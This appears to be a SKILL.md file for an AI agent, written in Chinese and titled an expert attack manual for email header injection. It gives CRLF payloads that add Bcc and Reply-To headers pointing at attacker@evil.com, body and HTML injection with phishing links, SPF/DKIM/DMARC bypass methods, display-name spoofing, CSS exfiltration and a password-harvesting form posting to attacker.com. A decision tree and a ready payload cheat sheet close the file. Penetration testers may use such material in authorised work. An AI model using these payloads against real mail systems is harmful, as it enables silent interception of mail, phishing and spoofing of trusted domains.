---
name: email-header-injection
description: >-
  邮件头注入与伪造手册。用于测试联系表单、邮件 API、密码重置流程或任何使用用户可控字段构造 SMTP 消息的功能。涵盖邮件头中的 CRLF 注入、SPF/DKIM/DMARC 绕过以及钓鱼放大效应。
---

# 技能：邮件头注入 — 专家攻击手册

> **AI 加载说明**：专家级邮件头注入与认证绕过。涵盖 SMTP CRLF 注入、SPF/DKIM/DMARC 规避、显示名称伪造以及邮件客户端渲染滥用。基础模型常忽略邮件头注入（技术层面）与邮件认证绕过（协议层面）之间的细微差别——本技能同时涵盖这两个攻击面。

## 0. 相关路由

- [crlf-injection](../crlf-injection/SKILL.md) — 通用 CRLF 注入；邮件头是特定的高价值汇聚点
- [ssrf-server-side-request-forgery](../ssrf-server-side-request-forgery/SKILL.md) — 当 SMTP 服务器可通过 SSRF 触达时（gopher://smtp）
- [open-redirect](../open-redirect/SKILL.md) — 密码重置邮件中的重定向作为钓鱼放大手段

---

## 1. SMTP 邮件头注入基础

SMTP 邮件头由 CRLF（`\r\n`）分隔。如果用户输入未经净化即被放入邮件头，注入 `%0d%0a`（或 `\r\n`）即可添加任意邮件头。

### 注入剖析

```
Normal header construction:
  To: user@example.com\r\n
  Subject: Contact Form\r\n
  From: noreply@target.com\r\n

Injected (via Subject field):
  Subject: Hello%0d%0aBcc: attacker@evil.com\r\n
  
Result:
  Subject: Hello\r\n
  Bcc: attacker@evil.com\r\n
```

### 可尝试的编码变体

| 编码 | Payload |
|---|---|
| URL 编码 | `%0d%0a` |
| 双重 URL 编码 | `%250d%250a` |
| Unicode | `\u000d\u000a` |
| 原始 CRLF | `\r\n`（在原始请求中） |
| 仅 LF | `%0a`（部分 SMTP 服务器接受不带 CR 的 LF） |
| 空字节 + CRLF | `%00%0d%0a` |

---

## 2. 攻击场景

### 2.1 BCC 注入 — 静默邮件外泄

```
Input field: email / name / subject
Payload: victim@target.com%0d%0aBcc:attacker@evil.com

Effect: attacker receives a copy of every email sent through this form
```

### 2.2 带邮件头堆叠的 CC 注入

```
Payload in "From name" field:
  John%0d%0aCc:attacker@evil.com%0d%0aBcc:spy@evil.com

Result headers:
  From: John
  Cc: attacker@evil.com
  Bcc: spy@evil.com
  ... (original headers continue)
```

### 2.3 正文注入 — 完全控制邮件内容

在 SMTP 中，空行（`\r\n\r\n`）将邮件头与正文分隔：

```
Payload in Subject:
  Urgent%0d%0a%0d%0aPlease click: https://evil.com/phish%0d%0a.%0d%0a

Result:
  Subject: Urgent
  
  Please click: https://evil.com/phish
  .
  
(Blank line terminates headers, everything after is body)
```

### 2.4 用于钓鱼的 Reply-To 操纵

```
Payload in From name:
  IT Support%0d%0aReply-To:attacker@evil.com

Victim sees "IT Support" as sender
Replies go to attacker@evil.com
```

### 2.5 用于 HTML 钓鱼的 Content-Type 注入

```
Payload:
  test%0d%0aContent-Type: text/html%0d%0a%0d%0a<h1>Password Reset</h1><a href="https://evil.com">Click here</a>

Overrides Content-Type → renders HTML in email client
```

---

## 3. 常见易受攻击模式

### PHP mail()

```php
$to = $_POST['email'];
$subject = $_POST['subject'];
$message = $_POST['message'];
$headers = "From: noreply@target.com";

// ALL parameters are injectable:
mail($to, $subject, $message, $headers);

// $to injection:    victim@x.com%0d%0aCc:attacker@evil.com
// $subject injection: Hello%0d%0aBcc:attacker@evil.com
// $headers injection: From: x%0d%0aBcc:attacker@evil.com
```

### Python smtplib

```python
msg = f"From: {user_from}\r\nTo: {user_to}\r\nSubject: {user_subject}\r\n\r\n{body}"
server.sendmail(from_addr, to_addr, msg)
# user_from / user_subject injectable if not sanitized
```

### Node.js nodemailer

```javascript
let mailOptions = {
    from: req.body.from,      // injectable
    to: 'admin@target.com',
    subject: req.body.subject, // injectable
    text: req.body.message
};
transporter.sendMail(mailOptions);
```

---

## 4. SPF / DKIM / DMARC 绕过技术

### 4.1 SPF（发送方策略框架）绕过

SPF 根据 DNS TXT 记录校验 `MAIL FROM` 信封发件人 IP。

| 技术 | 方法 |
|---|---|
| 子域委派 | 目标存在 `include:_spf.google.com`；攻击者使用 Google Workspace 以 `anything@mail.target.com` 身份发送 |
| include 链滥用 | `v=spf1 include:third-party.com` — 如果第三方允许宽泛发送 |
| DNS 查询上限（10） | SPF 最多允许 10 次 DNS 查询；超出此限制的链 → `permerror` → 部分接收方仍接受 |
| `+all` 配置错误 | `v=spf1 +all` 允许任意 IP（少见但存在） |
| `?all` 或 `~all` | Softfail/neutral → 大多数接收方仍会投递到收件箱 |
| 无 SPF 记录 | 没有 SPF 的域名 → 任何人都能以该域名发送 |

```bash
# Check SPF record:
dig TXT target.com +short
# Look for: v=spf1 ...

# Count DNS lookups (each include/a/mx/redirect = 1 lookup):
# >10 lookups = permerror = bypassed
```

### 4.2 DKIM（DomainKeys Identified Mail）绕过

DKIM 使用域名密钥对特定邮件头签名。绕过向量：

| 技术 | 方法 |
|---|---|
| `d=` 与 `From:` 不匹配 | DKIM 以 `d=subdomain.target.com` 签名，但 `From: ceo@target.com` — DKIM 有效，From 被伪造 |
| `l=` 标签滥用 | `l=` 限制签名的正文长度；攻击者在已签名部分之后追加内容 |
| 重放攻击 | 捕获有效的 DKIM 签名邮件，修改未签名邮件头后重发 |
| 缺少 `h=from` | 如果 `from` 头不在已签名头列表（`h=`）中，From 可被修改 |
| 密钥轮换窗口 | 在 DKIM 密钥轮换期间，旧 selector 可能仍然有效 |

```bash
# Check DKIM selector:
dig TXT selector._domainkey.target.com +short
# Common selectors: google, default, s1, s2, k1, dkim
```

### 4.3 DMARC（基于域的消息认证）绕过

DMARC 要求 SPF 或 DKIM 与 `From:` 邮件头域名**对齐**。

| 技术 | 方法 |
|---|---|
| 宽松对齐（`aspf=r`） | SPF 对 `sub.target.com` 通过，DMARC 对 `target.com` 接受 |
| 组织域 | 在宽松模式下 `mail.target.com` 与 `target.com` 对齐 |
| 无 DMARC 记录 | 没有 DMARC 的域名 → 无策略执行 |
| `p=none` | DMARC 存在但策略为 `none` → 不执行，仅报告 |
| 子域策略（`sp=none`） | 主域 `p=reject` 但 `sp=none` → 子域可被伪造 |

```bash
# Check DMARC:
dig TXT _dmarc.target.com +short
# Look for: v=DMARC1; p=none/quarantine/reject
```

### 4.4 显示名称伪造（处处有效）

即使 SPF/DKIM/DMARC 配置完美，显示名称也未经认证：

```
From: "admin@target.com" <attacker@evil.com>
From: "IT Security Team - target.com" <random@evil.com>
From: "noreply@target.com via Support" <attacker@evil.com>
```

大多数邮件客户端在收件箱视图中只显示显示名称。移动客户端尤其容易受到影响。

---

## 5. 邮件客户端渲染攻击

### 基于 CSS 的数据外泄

```html
<!-- In HTML email body -->
<style>
  #secret[value^="a"] { background: url('https://attacker.com/leak?char=a'); }
  #secret[value^="b"] { background: url('https://attacker.com/leak?char=b'); }
</style>
<input id="secret" value="TARGET_VALUE">
```

### 远程图片追踪

```html
<img src="https://attacker.com/track?email=victim@target.com&t=TIMESTAMP" width="1" height="1">
<!-- Invisible pixel — confirms email was opened, leaks IP, client info -->
```

### 表单 action 劫持

```html
<!-- Some email clients render forms -->
<form action="https://attacker.com/phish" method="POST">
  <input name="password" type="password" placeholder="Confirm your password">
  <button type="submit">Verify</button>
</form>
```

---

## 6. 联系表单 / 邮件 API 注入

```text
# REST API
POST /api/send-email {"to":"user@target.com\r\nBcc:attacker@evil.com","subject":"Hello","body":"Test"}

# URL-encoded form
name=John&email=victim%40target.com%0d%0aBcc%3aattacker%40evil.com&message=test

# GraphQL
mutation { sendEmail(to:"user@target.com\r\nBcc:attacker@evil.com" subject:"Test" body:"Hello") }
```

---

## 7. 测试方法论

```
1. Find email features: contact forms, password reset, invite/share, newsletters
2. Test CRLF: inject test%0d%0aX-Injected:true in each field → check received headers
3. Escalate: Bcc injection → body injection → Content-Type override
4. Parallel: dig TXT target.com (SPF) + dig TXT _dmarc.target.com (DMARC)
```

---

## 8. 决策树

```
Found email-sending feature?
│
├── User input goes into email headers?
│   ├── YES → Test CRLF injection
│   │   ├── %0d%0a in Subject/From/To field
│   │   │   ├── Extra header appears → CONFIRMED
│   │   │   │   ├── Inject Bcc: → silent exfiltration
│   │   │   │   ├── Inject body (blank line) → content control
│   │   │   │   └── Inject Reply-To: → redirect replies
│   │   │   │
│   │   │   └── Filtered? → Try encoding variants
│   │   │       ├── %250d%250a (double encode)
│   │   │       ├── %0a only (LF without CR)
│   │   │       └── Unicode \u000d\u000a
│   │   │
│   │   └── All encodings blocked → check SPF/DKIM/DMARC
│   │
│   └── NO (user input only in body) → limited impact
│       └── Check for HTML injection in email body
│           └── If HTML rendered → phishing / CSS exfil
│
├── Want to spoof emails from target domain?
│   ├── Check SPF: dig TXT target.com
│   │   ├── No SPF / +all / ~all → direct spoofing possible
│   │   └── -all → SPF blocks; check DKIM/DMARC
│   │
│   ├── Check DMARC: dig TXT _dmarc.target.com
│   │   ├── No DMARC / p=none → spoofing delivered
│   │   ├── p=quarantine → lands in spam but delivered
│   │   └── p=reject → blocked; try subdomain (sp= policy)
│   │
│   └── All strict → Display name spoofing only
│       └── "admin@target.com" <attacker@evil.com>
│
└── Testing password reset email?
    ├── Check for token in URL → open redirect chain?
    │   └── See ../open-redirect/SKILL.md
    └── Check for host header injection → password reset poisoning
        └── See ../http-host-header-attacks/SKILL.md
```

---

## 9. 快速参考 — 关键 Payload

```text
# BCC injection via Subject
Subject: Hello%0d%0aBcc:attacker@evil.com

# Body injection via From name
From: Test%0d%0a%0d%0aClick here: https://evil.com

# Reply-To hijack
From: Support%0d%0aReply-To:attacker@evil.com

# Full header stack injection
email=victim%40target.com%0d%0aCc%3aspy1%40evil.com%0d%0aBcc%3aspy2%40evil.com

# Display name spoof (no injection needed)
From: "security@target.com" <attacker@evil.com>
```
